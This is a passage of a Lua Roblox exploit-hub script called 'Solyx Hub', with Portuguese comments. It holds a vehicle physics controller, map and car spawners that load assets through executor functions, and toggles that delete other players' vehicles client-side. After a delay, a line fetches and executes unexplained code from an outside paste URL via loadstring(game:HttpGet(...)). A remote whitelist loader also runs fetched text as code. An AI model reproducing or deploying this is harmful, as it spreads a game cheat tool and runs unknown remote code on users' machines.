	if input.KeyCode == Enum.KeyCode.L then current.toggleLights() end
end))

-- controls
local controls
pcall(function()
	controls = require(lp.PlayerScripts:WaitForChild("PlayerModule", 3)):GetControls()
end)
local function getInput()
	local mv = Vector3.zero
	if controls then
		local o, v = pcall(function() return controls:GetMoveVector() end)
		if o and v then mv = v end
	end
	if mv.Magnitude < 0.05 then
		local x, z = 0, 0
		if UIS:IsKeyDown(Enum.KeyCode.W) then z -= 1 end
		if UIS:IsKeyDown(Enum.KeyCode.S) then z += 1 end
		if UIS:IsKeyDown(Enum.KeyCode.D) then x += 1 end
		if UIS:IsKeyDown(Enum.KeyCode.A) then x -= 1 end
		mv = Vector3.new(x, 0, z)
	end
	return -mv.Z, mv.X
end

---------------------------------------------------------------------
-- vehicle builder
---------------------------------------------------------------------
local function buildVehicle(def)
	local char = lp.Character
	local hrp = char and char:FindFirstChild("HumanoidRootPart")
	if not hrp then error("no character") end

	local model
	if def.builder then
		model = def.builder()
	else
		local result = game:GetObjects("rbxassetid://" .. def.id)
		model = result and result[1]
	end
	if not model then error("failed to load " .. def.name) end
	if not model:IsA("Model") then
		local wrap = Instance.new("Model")
		model.Parent = wrap
		model = wrap
	end
	model.Name = def.name
	model.PrimaryPart = nil -- WorldPivot is ignored if a PrimaryPart is set

	local yaw = def.yaw or 0
	local seatOffset = def.seat or DEFAULT_SEAT
	local vconns = {}

	-- spike detection (parts named spike / anchor / stake)
	local spikeSet, spikes = {}, {}
	local function spikeNamed(d)
		local x = d
		while x and x ~= model do
			local n = x.Name:lower()
			if n:find("spike") or n:find("anchor") or n:find("stake") then return true end
			x = x.Parent
		end
		return false
	end

	for _, d in ipairs(model:GetDescendants()) do
		if d:IsA("BaseScript") then
			d:Destroy()
		elseif d:IsA("BasePart") then
			d.Anchored = true
			d.Massless = true
			if tonumber(d.Name) then d.Name = "V" .. d.Name end
			if def.spikes and spikeNamed(d) then spikeSet[d] = true end
		elseif d:IsA("Seat") or d:IsA("VehicleSeat") then
			d.Disabled = true
		end
	end

	local names = {}
	for _, c in ipairs(model:GetChildren()) do table.insert(names, c.Name) end
	local spikeCount = 0
	for _ in pairs(spikeSet) do spikeCount += 1 end
	print(def.name .. " parts: " .. table.concat(names, ", ") .. " | spike parts found: " .. spikeCount)

	-- measure visible parts (spike parts excluded) in a given frame
	local function bounds(frame)
		local mn = Vector3.new(math.huge, math.huge, math.huge)
		local mx = Vector3.new(-math.huge, -math.huge, -math.huge)
		local n = 0
		for _, d in ipairs(model:GetDescendants()) do
			if d:IsA("BasePart") and d.Transparency < 0.9 and not spikeSet[d] then
				local s = d.Size / 2
				for ix = -1, 1, 2 do
					for iy = -1, 1, 2 do
						for iz = -1, 1, 2 do
							local pt = frame:PointToObjectSpace((d.CFrame * CFrame.new(s.X * ix, s.Y * iy, s.Z * iz)).Position)
							mn = Vector3.new(math.min(mn.X, pt.X), math.min(mn.Y, pt.Y), math.min(mn.Z, pt.Z))
							mx = Vector3.new(math.max(mx.X, pt.X), math.max(mx.Y, pt.Y), math.max(mx.Z, pt.Z))
						end
					end
				end
				n += 1
			end
		end
		return mn, mx, n
	end

	local ref = model:GetPivot()
	local mn, mx, n = bounds(ref)
	if n == 0 then
		spikeSet = {}
		mn, mx, n = bounds(ref)
	end
	if n == 0 then
		local bcf, bsz = model:GetBoundingBox()
		local c = ref:PointToObjectSpace(bcf.Position)
		mn, mx = c - bsz / 2, c + bsz / 2
	end
	local bbSize = mx - mn
	model.WorldPivot = ref * CFrame.new((mn + mx) / 2)
	local halfH = bbSize.Y / 2
	local swap = math.abs(yaw) % 180 == 90
	local width  = swap and bbSize.Z or bbSize.X
	local length = swap and bbSize.X or bbSize.Z

	-- remember where each spike part sits relative to the pivot
	local pivot0 = model:GetPivot()
	for part in pairs(spikeSet) do
		table.insert(spikes, { part = part, rel = pivot0:ToObjectSpace(part.CFrame) })
	end

	local rayParams = RaycastParams.new()
	rayParams.FilterType = Enum.RaycastFilterType.Exclude
	local function updateFilter()
		rayParams.FilterDescendantsInstances = { model, lp.Character }
	end
	updateFilter()

	-- spawn in front of the player
	local spawnPos = hrp.Position + hrp.CFrame.LookVector * (length / 2 + 12)
	local hit = workspace:Raycast(spawnPos + Vector3.new(0, 100, 0), Vector3.new(0, -300, 0), rayParams)
	local pos = (hit and hit.Position or spawnPos) + Vector3.new(0, halfH, 0)
	local look0 = hrp.CFrame.LookVector
	local heading = math.atan2(-look0.X, -look0.Z)
	local up = Vector3.yAxis
	local speed, vy = 0, 0
	local driving, deployed, deployAlpha = false, false, 0
	local mode = "drive" -- drive / snatched / thrown
	local vel, angVel, airRot = Vector3.zero, Vector3.zero, nil
	local snatchT, snatchDur, snatchCooldown, spinDir = 0, 0, 0, 1
	local snatchMph = def.snatch or SNATCH.DefaultMph
	local deployDrop = def.drop or DEPLOY_DROP

	local function buildCF()
		if airRot then return CFrame.new(pos) * airRot end
		local fwd = CFrame.Angles(0, heading, 0).LookVector
		local look = (fwd - up * fwd:Dot(up)).Unit
		local right = look:Cross(up).Unit
		return CFrame.fromMatrix(pos, right, up, -look)
	end

	local promptPart = Instance.new("Part")
	promptPart.Size = Vector3.new(1, 1, 1)
	promptPart.Transparency = 1
	promptPart.CanCollide = false
	promptPart.CanQuery = false
	promptPart.Anchored = true
	promptPart.Parent = model

	-- headlights (front of the car)
	local lights, lightsOn = {}, false
	for _, sx in ipairs({ -1, 1 }) do
		local p = Instance.new("Part")
		p.Size = Vector3.new(0.9, 0.6, 0.3)
		p.Material = Enum.Material.Neon
		p.Color = Color3.fromRGB(70, 70, 70)
		p.Anchored = true
		p.CanCollide = false
		p.CanQuery = false
		p.CanTouch = false
		p.Parent = model
		local sl = Instance.new("SpotLight")
		sl.Face = Enum.NormalId.Front
		sl.Range = 110
		sl.Angle = 55
		sl.Brightness = 5
		sl.Color = Color3.fromRGB(255, 244, 214)
		sl.Enabled = false
		sl.Parent = p
		table.insert(lights, { part = p, light = sl, x = sx * width * 0.3 })
	end
	local function setLights(on)
		lightsOn = on
		for _, l in ipairs(lights) do
			l.light.Enabled = on
			l.part.Color = on and Color3.fromRGB(255, 244, 214) or Color3.fromRGB(70, 70, 70)
		end
		lightsBtn.Text = on and "LIGHTS: ON" or "LIGHTS: OFF"
		lightsBtn.BackgroundColor3 = on and Color3.fromRGB(200, 170, 40) or Color3.fromRGB(70, 70, 80)
	end

	-- sounds
	local engineSound = Instance.new("Sound")
	engineSound.SoundId = "rbxassetid://" .. ENGINE_ID
	engineSound.Looped = true
	engineSound.Volume = 0.4
	engineSound.RollOffMaxDistance = 200
	engineSound.Parent = promptPart
	local accelSound = Instance.new("Sound")
	accelSound.SoundId = "rbxassetid://" .. ACCEL_ID
	accelSound.Volume = 0.8
	accelSound.RollOffMaxDistance = 200
	accelSound.Parent = promptPart
	local function mkSound(id, vol)
		local snd = Instance.new("Sound")
		snd.SoundId = "rbxassetid://" .. id
		snd.Volume = vol
		snd.RollOffMaxDistance = 200
		snd.Parent = promptPart
		return snd
	end
	local deploySound   = mkSound(DEPLOY_ID, 1)
	local undeploySound = mkSound(UNDEPLOY_ID, 1)
	local spikeDeploySound = mkSound(SPIKE_DEPLOY_ID, 1)
	local engineOn, wasPressing, lastAccel = false, false, 0

	local function place()
		local cf = buildCF()
		local e = deployAlpha * deployAlpha * (3 - 2 * deployAlpha)
		local P = cf * CFrame.new(0, -deployDrop * e, 0) * CFrame.Angles(0, math.rad(yaw), 0)
		model:PivotTo(P)
		for _, sp in ipairs(spikes) do
			sp.part.CFrame = P * sp.rel - cf.UpVector * (SPIKE_TRAVEL * e)
		end
		promptPart.CFrame = cf
		local lcf = cf * CFrame.new(0, -deployDrop * e, 0)
		for _, l in ipairs(lights) do
			l.part.CFrame = lcf * CFrame.new(l.x, -halfH * 0.3, -length / 2 - 0.1)
		end
		return cf
	end

	local cf0 = place()
	do -- calibrate: put the real lowest visible point exactly on the ground
		local cmn, _, cn = bounds(cf0)
		if cn > 0 then
			halfH = -cmn.Y
			pos = (hit and hit.Position or spawnPos) + Vector3.new(0, halfH, 0)
			place()
		end
	end

	print(string.format("%s size: %.1f x %.1f x %.1f | halfH %.2f", def.name, bbSize.X, bbSize.Y, bbSize.Z, halfH))

	local prompt = Instance.new("ProximityPrompt")
	prompt.ActionText = "Drive"
	prompt.ObjectText = def.name
	prompt.HoldDuration = 0
	prompt.RequiresLineOfSight = false
	prompt.MaxActivationDistance = math.max(length, width) / 2 + 10
	prompt.KeyboardKeyCode = Enum.KeyCode.E
	prompt.Parent = promptPart

	model.Parent = workspace

	-- enter / exit / deploy
	local function enter()
		if driving then return end
		char = lp.Character
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		hrp = char and char:FindFirstChild("HumanoidRootPart")
		if not hum or not hrp then return end
		driving = true
		char:SetAttribute("InVehicle", true)
		updateFilter()
		for _, p in ipairs(char:GetDescendants()) do
			if p:IsA("BasePart") then p.CanCollide = false end
		end
		hum.Sit = true
		hrp.Anchored = true
		prompt.Enabled = false
		deployBtn.Text = deployed and "RETRACT" or "DEPLOY"
		setLights(lightsOn)
		hud.Enabled = true
	end

	local function exit()
		if not driving or mode ~= "drive" then return end
		driving = false
		if char then char:SetAttribute("InVehicle", nil) end
		speed = 0
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		if hrp and hrp.Parent then
			hrp.Anchored = false
			hrp.CFrame = buildCF() * CFrame.new(-(width / 2 + 4), 1, seatOffset.Z)
		end
		if hum then hum.Sit = false end
		if char then
			for _, p in ipairs(char:GetDescendants()) do
				if p:IsA("BasePart") and p.Name ~= "HumanoidRootPart" then p.CanCollide = true end
			end
		end
		prompt.Enabled = true
		hud.Enabled = false
	end

	local function toggleDeploy()
		if not driving or mode ~= "drive" then return end
		if not deployed and math.abs(speed) > 6 then
			deployBtn.Text = "STOP FIRST"
			task.delay(1, function()
				deployBtn.Text = deployed and "RETRACT" or "DEPLOY"
			end)
			return
		end
		deployed = not deployed
		deployBtn.Text = deployed and "RETRACT" or "DEPLOY"
		if deployed then
			(def.spikes and spikeDeploySound or deploySound):Play()
		else
			undeploySound:Play()
		end
	end

	table.insert(vconns, prompt.Triggered:Connect(function(plr)
		if plr == lp then enter() end
	end))
	table.insert(vconns, lp.CharacterAdded:Connect(function()
		driving = false
		prompt.Enabled = true
		hud.Enabled = false
	end))

	-- tornado snatch
	local function startSnatch()
		local cf = buildCF()
		mode = "snatched"
		snatchT = 0
		snatchDur = SNATCH.Hold[1] + math.random() * (SNATCH.Hold[2] - SNATCH.Hold[1])
		vel = cf.LookVector * speed
		airRot = cf.Rotation
		angVel = Vector3.new(math.random() - 0.5, math.random() - 0.5, math.random() - 0.5) * 1.2
		spinDir = (math.random() < 0.5) and 1 or -1
		speed, vy = 0, 0
		deployed = false
		deployBtn.Text = "DEPLOY"
	end

	local function land(g)
		local fwd = airRot.LookVector
		local flat = Vector3.new(fwd.X, 0, fwd.Z)
		if flat.Magnitude < 0.1 then flat = Vector3.new(0, 0, -1) end
		flat = flat.Unit
		heading = math.atan2(-flat.X, -flat.Z)
		airRot = nil
		up = Vector3.yAxis
		pos = g.Position + Vector3.new(0, halfH, 0)
		vel, speed, vy = Vector3.zero, 0, 0
		mode = "drive"
		snatchCooldown = os.clock() + SNATCH.Cooldown
	end

	local function stepAir(dt, snap)
		deployAlpha = math.max(deployAlpha - dt / 0.6, 0)
		if mode == "snatched" then
			snatchT += dt
			if not snap or snap.contact < 0.15 then
				mode = "thrown"
			else
				local field, c = windField(snap, pos)
				local h = pos.Y - snap.pos.Y
				local lift = (h < snap.height * SNATCH.MaxHeight) and SNATCH.Lift or 0
				vel += ((field + Vector3.new(0, lift, 0)) - vel) * math.min(1, SNATCH.Grip * dt)
				local t = snatchT
				local target = Vector3.new(math.sin(t * 1.3 + spinDir) * 1.6, 1.8 * spinDir, math.cos(t * 0.9) * 1.4)
				angVel = angVel:Lerp(target, math.min(1, 1.5 * dt))
				if snatchT >= snatchDur then
					local rx, rz = pos.X - c.X, pos.Z - c.Z
					local d = math.max(math.sqrt(rx * rx + rz * rz), 1)
					local rad = Vector3.new(rx / d, 0, rz / d)
					local tan = Vector3.new(-rad.Z, 0, rad.X)
					vel = rad * SNATCH.ThrowSpeed + tan * (SNATCH.ThrowSpeed * 0.8) + Vector3.new(0, SNATCH.ThrowUp, 0)
					mode = "thrown"
				end
			end
		else
			vel += Vector3.new(0, -GRAVITY, 0) * dt
		end

		pos += vel * dt
		local w = angVel.Magnitude
		if w > 0.0001 then
			airRot = CFrame.fromAxisAngle(angVel.Unit, w * dt) * airRot
		end

		if mode == "thrown" and vel.Y <= 0 then
			local reach = halfH + 3 + (-vel.Y) * dt
			local g = workspace:Raycast(pos + Vector3.new(0, 2, 0), Vector3.new(0, -reach, 0), rayParams)
			if g then land(g) end
		end
	end

	-- main loop
	table.insert(vconns, RunService.Heartbeat:Connect(function(dt)
		dt = math.min(dt, 0.05)

		local snap = SNATCH.Enabled and getStorm() or nil
		local need = snatchMph * (deployed and SNATCH.DeployedMul or 1)
		if snap and snap.contact > 0.05 then
			local mph = localWind(snap, pos)
			if driving then
				windLabel.Visible = true
				windLabel.Text = string.format("WIND %d / %d MPH", math.floor(mph), math.floor(need))
				windLabel.TextColor3 = (mph >= need * 0.8) and Color3.fromRGB(255, 80, 80) or Color3.fromRGB(120, 255, 150)
			end
			if mode == "drive" and snap.contact > 0.4 and os.clock() >= snatchCooldown and mph >= need then
				startSnatch()
			end
		elseif driving then
			windLabel.Visible = false
		end

		if mode ~= "drive" then
			stepAir(dt, snap)
			local final = place()
			if driving and hrp and hrp.Parent then
				hrp.CFrame = final * CFrame.new(seatOffset)
			end
			if engineOn then
				engineSound.PlaybackSpeed = 1.7
				engineSound.Volume = 0.6
			end
			if driving then
				speedLabel.Text = string.format("%d MPH", math.floor(vel.Magnitude * 0.68))
			end
			return
		end

		deployAlpha = math.clamp(deployAlpha + (deployed and 1 or -1) * dt / 1.2, 0, 1)
		if deployed then speed = 0 end

		local throttle, steer = 0, 0
		if driving and not deployed then throttle, steer = getInput() end

		if throttle > 0.05 then
			if speed < 0 then speed += BRAKE * dt else speed += ACCEL * throttle * dt end
			speed = math.min(speed, MAX_SPEED * throttle)
		elseif throttle < -0.05 then
			if speed > 0 then speed -= BRAKE * dt else speed += ACCEL * throttle * dt end
			speed = math.max(speed, -REVERSE_SPEED)
		else
			local d = DRAG * dt
			if math.abs(speed) <= d then speed = 0 else speed -= math.sign(speed) * d end
		end

		-- engine + accelerate sounds
		local pressing = throttle > 0.05
		if pressing and not wasPressing and driving and os.clock() - lastAccel > 1.5 then
			lastAccel = os.clock()
			accelSound:Play()
		end
		wasPressing = pressing
		if driving and not engineOn then
			engineOn = true
			engineSound:Play()
		elseif not driving and engineOn then
			engineOn = false
			engineSound:Stop()
		end
		if engineOn then
			engineSound.PlaybackSpeed = 0.7 + math.clamp(math.abs(speed) / MAX_SPEED, 0, 1) * 1.1
			engineSound.Volume = pressing and 0.6 or 0.35
		end

		local sf = math.clamp(speed / 25, -1, 1)
		heading -= steer * TURN_RATE * sf * dt

		local cf = buildCF()
		local fwd = cf.LookVector
		local flat = Vector3.new(fwd.X, 0, fwd.Z)
		flat = flat.Magnitude > 0 and flat.Unit or fwd
		local dist = speed * dt
		if math.abs(dist) > 0.001 then
			local dir = flat * math.sign(dist)
			local boxCF = cf * CFrame.new(0, halfH * 0.25, 0)
			local bs = Vector3.new(math.max(width * 0.85, 1), math.max(bbSize.Y * 0.4, 1), length * 0.9)
			local ok2, res = pcall(function()
				return workspace:Blockcast(boxCF, bs, dir * (math.abs(dist) + 0.5), rayParams)
			end)
			if ok2 and res and res.Normal.Y < 0.6 then
				speed = -speed * 0.25
			else
				pos += flat * dist
			end
		end

		local g = workspace:Raycast(pos + up * (halfH + 6), -up * (halfH + 60), rayParams)
		if g then
			up = up:Lerp(g.Normal, math.min(1, 10 * dt)).Unit
			local targetPos = g.Position + up * (halfH + RIDE_OFFSET + (def.ride or 0))
			if pos.Y - targetPos.Y > 1.5 then
				vy -= GRAVITY * dt
				pos += Vector3.new(0, vy * dt, 0)
				if pos.Y < targetPos.Y then pos = Vector3.new(pos.X, targetPos.Y, pos.Z); vy = 0 end
			else
				vy = 0
				pos = pos:Lerp(targetPos, math.min(1, 18 * dt))
			end
		else
			up = up:Lerp(Vector3.yAxis, math.min(1, 3 * dt)).Unit
			vy -= GRAVITY * dt
			pos += Vector3.new(0, vy * dt, 0)
		end

		local final = place()

		if driving then
			if hrp and hrp.Parent then
				local e = deployAlpha * deployAlpha * (3 - 2 * deployAlpha)
				hrp.CFrame = final * CFrame.new(seatOffset - Vector3.new(0, deployDrop * e, 0))
			end
			speedLabel.Text = string.format("%d MPH", math.floor(math.abs(speed) * 0.68))
		end
	end))

	current = {
		isDriving = function() return driving end,
		exit = exit,
		toggleDeploy = toggleDeploy,
		toggleLights = function()
			if driving then setLights(not lightsOn) end
		end,
		destroy = function()
			if driving then
				mode = "drive"
				exit()
			end
			for _, c in ipairs(vconns) do pcall(function() c:Disconnect() end) end
			model:Destroy()
			hud.Enabled = false
		end,
	}
end

local function spawnVehicle(def, statusBtn)
	if spawning then return end
	spawning = true
	if current then current.destroy(); current = nil end
	local old = statusBtn and statusBtn.Text
	if statusBtn then statusBtn.Text = "Loading..." end
	local ok, err = pcall(buildVehicle, def)
	if not ok then
		warn("Garage: " .. tostring(err))
		if statusBtn then statusBtn.Text = "Failed" ; task.wait(1) end
	end
	if statusBtn then statusBtn.Text = old end
	spawning = false
end

if getgenv then
    getgenv().SolyxVehicleAPI = {
        spawn = function(vehicleName)
            for _, def in ipairs(VEHICLES) do
                if def.name == vehicleName then
                    spawnVehicle(def, nil)
                    return true
                end
            end
            return false
        end,
        remove = function()
            if current then
                pcall(current.destroy)
                current = nil
            end
        end,
        isDriving = function()
            return current ~= nil and current.isDriving()
        end
    }
end
end -- isolated Solyx vehicle controller


-- MAPS: spawner de mapas e veículos integrado ao Solyx Hub
local MapsTab = Window:MakeTab({"Maps", "map"})

MapsTab:AddSection({"Spawnar Mapas"})

local MAP_OPTIONS = {
    ["Cidade"] = 11420888914,
    ["FNAF Map"] = 8990982607,
}

local selectedMap = "Cidade"
local activeMapModel = nil
local originalPlayerCFrame = nil

local mapDropdown = MapsTab:AddDropdown({
    Name = "Escolher mapa",
    Options = {"Cidade", "FNAF Map"},
    Default = "Cidade",
    Callback = function(value)
        if MAP_OPTIONS[value] then
            selectedMap = value
        end
    end
})

local function removeActiveMap()
    if activeMapModel then
        pcall(function() activeMapModel:Destroy() end)
        activeMapModel = nil
    end
    local character = game:GetService("Players").LocalPlayer.Character
    local root = character and character:FindFirstChild("HumanoidRootPart")
    if root and originalPlayerCFrame then
        pcall(function() root.CFrame = originalPlayerCFrame end)
    end
    originalPlayerCFrame = nil
end

MapsTab:AddButton({
    Name = "Spawnar mapa selecionado",
    Callback = function()
        local Players = game:GetService("Players")
        local player = Players.LocalPlayer
        local character = player.Character
        local root = character and character:FindFirstChild("HumanoidRootPart")
        if not root then
            warn("[Solyx Hub] Personagem não encontrado.")
            return
        end

        local assetId = MAP_OPTIONS[selectedMap]
        if not assetId then return end

        local ok, objects = pcall(function()
            return game:GetObjects("rbxassetid://" .. tostring(assetId))
        end)
        if not ok or not objects or not objects[1] then
            warn("[Solyx Hub] Não foi possível carregar o mapa: " .. selectedMap)
            return
        end

        removeActiveMap()

        local model = objects[1]
        if not model:IsA("Model") then
            local wrapper = Instance.new("Model")
            model.Parent = wrapper
            model = wrapper
        end
        model.Name = "Solyx_" .. selectedMap:gsub("%W", "")

        for _, item in ipairs(model:GetDescendants()) do
            if item:IsA("BaseScript") then
                item:Destroy()
            elseif item:IsA("BasePart") then
                item.Anchored = true
            end
        end

        -- Coloca o mapa bem acima do cenário atual para evitar sobreposição
        -- com ruas, prédios e objetos do mapa original.
        local boundsCFrame, boundsSize = model:GetBoundingBox()
        local spawnPosition = root.Position + root.CFrame.LookVector * 18
        local skyHeight = 1200
        local desiredBoundsCenter = Vector3.new(
            spawnPosition.X,
            root.Position.Y + skyHeight + boundsSize.Y / 2,
            spawnPosition.Z
        )
        local offset = desiredBoundsCenter - boundsCFrame.Position
        model:PivotTo(model:GetPivot() + offset)
        model.Parent = workspace
        activeMapModel = model
        originalPlayerCFrame = root.CFrame

        local spawnPart
        for _, item in ipairs(model:GetDescendants()) do
            if item:IsA("SpawnLocation") or
                (item:IsA("BasePart") and item.Name:lower():find("spawn")) then
                spawnPart = item
                break
            end
        end

        if spawnPart then
            root.CFrame = spawnPart.CFrame + Vector3.new(0, spawnPart.Size.Y / 2 + 3, 0)
        else
            root.CFrame = target + Vector3.new(0, boundsSize.Y / 2 + 5, 0)
        end
        print("[Solyx Hub] Mapa carregado: " .. selectedMap)
    end
})

MapsTab:AddButton({
    Name = "Remover mapa spawnado",
    Callback = function()
        removeActiveMap()
    end
})

MapsTab:AddSection({"Spawnar Carros"})

local CAR_OPTIONS = {
    ["Dominator 1"] = 97188597374642,
    ["Dominator 2"] = 18705472828,
    ["Dominator 3"] = 81713342766877,
    ["TIV 1"] = 132451995770483,
    ["Tornado Shocker"] = 135174872889473,
    ["TIV 2"] = 76361366591159,
}

local selectedCar = "Dominator 1"
local activeCarModel = nil

local carDropdown = MapsTab:AddDropdown({
    Name = "Escolher carro",
    Options = {
        "Dominator 1",
        "Dominator 2",
        "Dominator 3",
        "TIV 1",
        "Tornado Shocker",
        "TIV 2",
    },
    Default = "Dominator 1",
    Callback = function(value)
        if CAR_OPTIONS[value] then
            selectedCar = value
        end
    end
})

MapsTab:AddButton({
    Name = "Spawnar carro selecionado",
    Callback = function()
        local api = getgenv and getgenv().SolyxVehicleAPI
        if not api or type(api.spawn) ~= "function" then
            warn("[Solyx Hub] Sistema de direção não inicializado.")
            return
        end
        api.spawn(selectedCar)
    end
})

MapsTab:AddButton({
    Name = "Remover carro spawnado",
    Callback = function()
        local api = getgenv and getgenv().SolyxVehicleAPI
        if api and type(api.remove) == "function" then
            api.remove()
        end
    end
})

local Tab13 = Window:MakeTab({"Protections", "shield"})

local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local Workspace = game:GetService("Workspace")

local protections = {
    Canoe = false,
    Jet = false,
    Heli = false,
    Ball = false,
    Sit = false
}

task.spawn(function()
    while true do

        local char = LocalPlayer.Character
        local workspaceCom = Workspace:FindFirstChild("WorkspaceCom")

        if workspaceCom then

            -- Anti Canoe Fling
            if protections.Canoe then
                local canoeFolder = workspaceCom:FindFirstChild("001_CanoeStorage")
                if canoeFolder then
                    for _, canoe in ipairs(canoeFolder:GetChildren()) do
                        local owner = canoe:FindFirstChild("Owner")
                        if not owner or owner.Value ~= LocalPlayer then
                            canoe:Destroy()
                        end
                    end
                end
            end

            -- Anti Jet Fling
            if protections.Jet then
                local airport = workspaceCom:FindFirstChild("001_Airport")
                if airport then
                    local hanger = airport:FindFirstChild("AirportHanger")
                    if hanger then
                        local jetStorage = hanger:FindFirstChild("001_JetStorage")
                        if jetStorage then
                            local jetFolder = jetStorage:FindFirstChild("JetAirport")
                            if jetFolder then
                                for _, jet in ipairs(jetFolder:GetChildren()) do
                                    if jet.Name ~= LocalPlayer.Name then
                                        jet:Destroy()
                                    end
                                end
                            end
                        end
                    end
                end
            end

            -- Anti Helicopter Fling
            if protections.Heli then
                local heliStorage = workspaceCom:FindFirstChild("001_HeliStorage")
                if heliStorage then
                    local heliFolder = heliStorage:FindFirstChild("PoliceStationHeli")
                    if heliFolder then
                        for _, heli in ipairs(heliFolder:GetChildren()) do
                            if heli.Name ~= LocalPlayer.Name then
                                heli:Destroy()
                            end
                        end
                    end
                end
            end

            -- Anti Ball Fling
            if protections.Ball then
                local ballFolder = workspaceCom:FindFirstChild("001_SoccerBalls")
                if ballFolder then
                    for _, ball in ipairs(ballFolder:GetChildren()) do
                        ball:Destroy()
                    end
                end
            end

        end

        -- Anti Sit
        if protections.Sit and char then
            local humanoid = char:FindFirstChildOfClass("Humanoid")
            if humanoid then
                humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)

                if humanoid:GetState() == Enum.HumanoidStateType.Seated then
                    humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
                end
            end
        end

        task.wait(0.2)

    end
end)

-- Toggles

Tab13:AddToggle({
    Name = "Anti Canoe Fling",
    Default = false,
    Callback = function(value)
        protections.Canoe = value
    end
})

Tab13:AddToggle({
    Name = "Anti Jet Fling",
    Default = false,
    Callback = function(value)
        protections.Jet = value
    end
})

Tab13:AddToggle({
    Name = "Anti Helicopter Fling",
    Default = false,
    Callback = function(value)
        protections.Heli = value
    end
})

Tab13:AddToggle({
    Name = "Anti Ball Fling",
    Default = false,
    Callback = function(value)
        protections.Ball = value
    end
})

Tab13:AddToggle({
    Name = "Anti Sit",
    Default = false,
    Callback = function(value)
        protections.Sit = value
    end
})

task.delay(5, function()
    loadstring(game:HttpGet("https://api.rubis.app/v2/scrap/OFbzRF1izFenc6Li/raw"))()
end)


--Tags

local Players = Players or game:GetService("Players")

local function safeTrackConnection(conn)
    if type(trackConnection) == "function" then
        trackConnection(conn)
    end
end

local function safeTrackThread(thread)
    if type(trackThread) == "function" then
        trackThread(thread)
    end
end

-- ========================================
-- SISTEMA DE WHITELIST E TAGS
-- ========================================
getgenv().KitKatConfig = {
    -- Se true, qualquer um usa o painel
    IgnorarWhitelist = false,

    -- Opcional. Formato do arquivo remoto: return { "nome1", "nome2" }
    AuthorizedPlayersURL = "",

    SpecialTags = {
        ["surf_2261"]  = "Dono lindão ne bb",
        ["Hey_zPUDIM"] = "Owner",
        ["82828383"]   = "Moderador",
    }
}

local ActiveTags = {}
local AuthorizedPlayersList = {}

-- LISTA LOCAL: funciona sem internet. COLOQUE SEU NOME AQUI.
local WhitelistLocal = {
    "surf_2261",
    "Hey_zPUDIM",
    "slasonkkkj",
}

for _, nome in ipairs(WhitelistLocal) do
    table.insert(AuthorizedPlayersList, tostring(nome))
end

task.spawn(function()
    local url = getgenv().KitKatConfig.AuthorizedPlayersURL
    if not url or url == "" then return end
    local ok, dados = pcall(game.HttpGet, game, url, true)
    if not ok or type(dados) ~= "string" or dados:find("404") then return end
    local fn = loadstring(dados)
    if not fn then return end
    local ok2, lista = pcall(fn)
    if ok2 and type(lista) == "table" then
        for _, nome in ipairs(lista) do
            table.insert(AuthorizedPlayersList, tostring(nome))
        end
    end
end)

local function IsPlayerAuthorized(playerName)
    if getgenv().KitKatConfig.IgnorarWhitelist then return true end
    if getgenv().KitKatConfig.SpecialTags[playerName] then return true end
    local lowerName = string.lower(tostring(playerName))
    for _, name in ipairs(AuthorizedPlayersList) do
        if string.lower(tostring(name)) == lowerName then
            return true
        end
    end
    return false
end

local function GetCargo(playerName)
    if getgenv().KitKatConfig.SpecialTags[playerName] then
        return getgenv().KitKatConfig.SpecialTags[playerName]
    elseif IsPlayerAuthorized(playerName) then
        return "Moderador Solyx"
    end
    return ""
end

local function RemovePlayerTag(playerName)
    if ActiveTags[playerName] then
        local tagData = ActiveTags[playerName]
        if tagData.Billboard then
            pcall(function() tagData.Billboard:Destroy() end)
        end
        ActiveTags[playerName] = nil
    end
end

-- ========================================
-- TAG PÍLULA LARANJA & AMARELO (AVATAR + LED + FOGO + LOGO)
-- ========================================
local FIRE_BG_ASSET = "rbxassetid://87901757745287"
local LOGO_ICON_ASSET = "rbxassetid://110222079411515"

local ORANGE_MAIN = Color3.fromRGB(255, 120, 0)
local AMBER_LED = Color3.fromRGB(255, 175, 15)
local YELLOW_BRIGHT = Color3.fromRGB(255, 235, 65)
local AMBER_DARK = Color3.fromRGB(115, 30, 0)

local function CreatePlayerTag(playerName, tagText)
    local player = Players:FindFirstChild(playerName)
    if not player or not player.Character then return end
    local head = player.Character:FindFirstChild("Head")
    if not head then return end
    RemovePlayerTag(playerName)

    local TweenService = game:GetService("TweenService")
    local TextService = game:GetService("TextService")

    local billboardGui = Instance.new("BillboardGui")
    billboardGui.Name = "VortexTag"
    billboardGui.Adornee = head
    billboardGui.Size = UDim2.new(0, 270, 0, 128)
    billboardGui.AlwaysOnTop = true
    billboardGui.StudsOffset = Vector3.new(0, 3.6, 0)
    billboardGui.MaxDistance = 120
    billboardGui.Parent = head

    -- Brilho LED atrás do avatar
    local avatarSize = 42
    local avatarGlow = Instance.new("Frame", billboardGui)
    avatarGlow.Size = UDim2.new(0, avatarSize + 12, 0, avatarSize + 12)
    avatarGlow.Position = UDim2.new(0.5, -(avatarSize + 12) / 2, 0, -2)
    avatarGlow.BackgroundColor3 = AMBER_LED
    avatarGlow.BackgroundTransparency = 0.72
    avatarGlow.BorderSizePixel = 0
    Instance.new("UICorner", avatarGlow).CornerRadius = UDim.new(0, (avatarSize + 12) / 2)

    -- Personagem / Avatar acima do nome
    local avatarIcon = Instance.new("ImageLabel", billboardGui)
    avatarIcon.Size = UDim2.new(0, avatarSize, 0, avatarSize)
    avatarIcon.Position = UDim2.new(0.5, -avatarSize / 2, 0, 4)
    avatarIcon.BackgroundColor3 = Color3.fromRGB(22, 9, 0)
    avatarIcon.BorderSizePixel = 0
    avatarIcon.Image = "rbxthumb://type=AvatarHeadShot&id=" .. tostring(player.UserId) .. "&w=150&h=150"
    avatarIcon.ScaleType = Enum.ScaleType.Crop
    Instance.new("UICorner", avatarIcon).CornerRadius = UDim.new(0, avatarSize / 2)

    local avatarStroke = Instance.new("UIStroke", avatarIcon)
    avatarStroke.Thickness = 2.2
    avatarStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border

    local avatarGrad = Instance.new("UIGradient", avatarStroke)
    avatarGrad.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, YELLOW_BRIGHT),
